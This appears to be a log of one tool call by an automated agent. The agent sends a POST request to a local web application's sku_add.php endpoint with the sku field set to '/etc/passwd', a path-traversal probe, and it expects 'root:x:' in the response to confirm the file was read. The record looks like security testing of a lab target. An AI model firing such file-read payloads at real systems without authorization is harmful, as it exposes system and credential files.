# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response for file content indicators like 'root:x:'","directly_call_identifier":"test_sku_add_path_traversal_abs","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"sku=/etc/passwd\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

